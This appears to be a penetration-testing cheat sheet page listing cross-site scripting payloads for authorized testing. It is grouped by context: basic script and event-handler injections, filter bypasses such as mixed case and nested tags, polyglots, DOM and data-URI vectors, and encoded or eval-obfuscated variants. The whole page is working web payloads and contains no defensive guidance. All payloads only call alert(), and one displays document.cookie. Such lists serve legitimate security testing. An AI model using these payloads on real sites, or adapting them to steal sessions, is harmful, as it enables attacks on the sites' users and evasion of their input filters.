---
description: >-
  Curated Cross-Site Scripting (XSS) payloads for authorized testing of reflected,
  stored, and DOM-based injection points, grouped by execution context.
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XSS

## XSS Payloads & Filter Bypass — Cheat Sheet

{% hint style="info" %}
**What is XSS?**

Cross-Site Scripting (XSS) allows injected HTML or JavaScript to execute in a victim's browser. Payload choice depends on input context: HTML, attributes, JavaScript, URLs, or DOM sinks.
{% endhint %}

<details open>

<summary>Basic Payloads</summary>

{% code title="Classic script injection" overflow="wrap" %}
```html
<script>alert(1)</script>
```
{% endcode %}

{% code title="Show current domain" overflow="wrap" %}
```html
<script>alert(document.domain)</script>
```
{% endcode %}

{% code title="Read accessible cookies" overflow="wrap" %}
```html
<script>alert(document.cookie)</script>
```
{% endcode %}

{% code title="Image error handler" overflow="wrap" %}
```html
<img src=x onerror=alert(1)>
```
{% endcode %}

{% code title="SVG load event" overflow="wrap" %}
```html
<svg onload=alert(1)>
```
{% endcode %}

{% code title="JavaScript URI scheme" overflow="wrap" %}
```html
javascript:alert(document.domain)
```
{% endcode %}

</details>

<details open>

<summary>Event Handlers</summary>

{% code title="Body load event" overflow="wrap" %}
```html
<body onload=alert(1)>
```
{% endcode %}

{% code title="Autofocus input" overflow="wrap" %}
```html
<input onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Marquee start event" overflow="wrap" %}
```html
<marquee onstart=alert(1)>
```
{% endcode %}

{% code title="Details toggle event" overflow="wrap" %}
```html
<details open ontoggle=alert(1)>
```
{% endcode %}

{% code title="Video error handler" overflow="wrap" %}
```html
<video src=x onerror=alert(1)>
```
{% endcode %}

{% code title="Mouse over event" overflow="wrap" %}
```html
<div onmouseover="alert(1)">hover me</div>
```
{% endcode %}

{% code title="Mouse enter event" overflow="wrap" %}
```html
<div onmouseenter="alert(1)">hover me</div>
```
{% endcode %}

{% code title="Click handler" overflow="wrap" %}
```html
<a href="#" onclick="alert(1)">click</a>
```
{% endcode %}

{% code title="Blur with autofocus trick" overflow="wrap" %}
```html
<input onblur=alert(1) autofocus><input autofocus>
```
{% endcode %}

{% code title="Select focus event" overflow="wrap" %}
```html
<select onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Textarea focus event" overflow="wrap" %}
```html
<textarea onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Keygen focus event" overflow="wrap" %}
```html
<keygen onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Audio loadstart event" overflow="wrap" %}
```html
<audio src onloadstart=alert(1)>
```
{% endcode %}

{% code title="Form submit handler" overflow="wrap" %}
```html
<form onsubmit=alert(1)><input type=submit>
```
{% endcode %}

{% code title="Object with JavaScript URI" overflow="wrap" %}
```html
<object data="javascript:alert(1)">
```
{% endcode %}

{% code title="Void href with mouse event" overflow="wrap" %}
```html
<a href="javascript:void(0)" onmouseover=alert(1)>x</a>
```
{% endcode %}

</details>

<details open>

<summary>Filter Bypasses & Context Escapes</summary>

{% code title="Mixed-case script tag" overflow="wrap" %}
```html
<ScRiPt>alert(1)</ScRiPt>
```
{% endcode %}

{% code title="Nested tag bypass" overflow="wrap" %}
```html
<scr<script>ipt>alert(1)</scr</script>ipt>
```
{% endcode %}

{% code title="Template literal instead of parentheses" overflow="wrap" %}
```html
<script>alert`1`</script>
```
{% endcode %}

{% code title="HTML entity encoding in handler" overflow="wrap" %}
```html
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
```
{% endcode %}

{% code title="Unicode escape in JavaScript" overflow="wrap" %}
```html
<img src=x onerror=\u0061lert(1)>
```
{% endcode %}

{% code title="Slash instead of space" overflow="wrap" %}
```html
<img/src=x onerror=alert(1)>
```
{% endcode %}

{% code title="Comment to close tag" overflow="wrap" %}
```html
<img src=x onerror=alert(1)//>
```
{% endcode %}

{% code title="SVG without whitespace" overflow="wrap" %}
```html
<svg/onload=alert(1)>
```
{% endcode %}

{% code title="Break out of an attribute" overflow="wrap" %}
```html
"><img src=x onerror=alert(1)>
```
{% endcode %}

{% code title="Break out of a JavaScript string" overflow="wrap" %}
```javascript
'-alert(1)-'
```
{% endcode %}

{% code title="Close and reopen script block" overflow="wrap" %}
```html
</script><script>alert(1)</script>
```
{% endcode %}

</details>

<details open>

<summary>Polyglots</summary>

{% code title="Multi-context polyglot" overflow="wrap" %}
```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```
{% endcode %}

{% code title="Gareth Heyes polyglot" overflow="wrap" %}
```html
';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>"><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>
```
{% endcode %}

{% code title="Short attribute escape polyglot" overflow="wrap" %}
```html
"><svg/onload=alert(1)>//
```
{% endcode %}

{% code title="Multi-context tag polyglot" overflow="wrap" %}
```html
javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>
```
{% endcode %}

</details>

<details open>

<summary>URL, DOM & Protocol Contexts</summary>

{% code title="Hash fragment injection" overflow="wrap" %}
```html
#<img src=x onerror=alert(1)>
```
{% endcode %}

{% code title="HTML data URI" overflow="wrap" %}
```html
data:text/html,<script>alert(1)</script>
```
{% endcode %}

{% code title="Base64 HTML data URI" overflow="wrap" %}
```html
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```
{% endcode %}

{% code title="window.name injection" overflow="wrap" %}
```javascript
window.name='<script>alert(1)</script>'
```
{% endcode %}

{% code title="Location assignment" overflow="wrap" %}
```javascript
document.location="javascript:alert(1)"
```
{% endcode %}

</details>

<details open>

<summary>Encoding & Obfuscation</summary>

{% code title="URL-encoded script tag" overflow="wrap" %}
```text
%3Cscript%3Ealert(1)%3C/script%3E
```
{% endcode %}

{% code title="Double URL-encoded script tag" overflow="wrap" %}
```text
%253Cscript%253Ealert(1)%253C/script%253E
```
{% endcode %}

{% code title="Hexadecimal HTML entities" overflow="wrap" %}
```html
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
```
{% endcode %}

{% code title="Decimal HTML entities" overflow="wrap" %}
```html
&#60;script&#62;alert(1)&#60;/script&#62;
```
{% endcode %}

{% code title="JavaScript hexadecimal escape" overflow="wrap" %}
```javascript
\x3cscript\x3ealert(1)\x3c/script\x3e
```
{% endcode %}

{% code title="JavaScript Unicode escape" overflow="wrap" %}
```javascript
\u003cscript\u003ealert(1)\u003c/script\u003e
```
{% endcode %}

{% code title="Base64 decoded with eval" overflow="wrap" %}
```html
<script>eval(atob("YWxlcnQoMSk="))</script>
```
{% endcode %}

{% code title="String.fromCharCode with eval" overflow="wrap" %}
```html
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
```
{% endcode %}

</details>
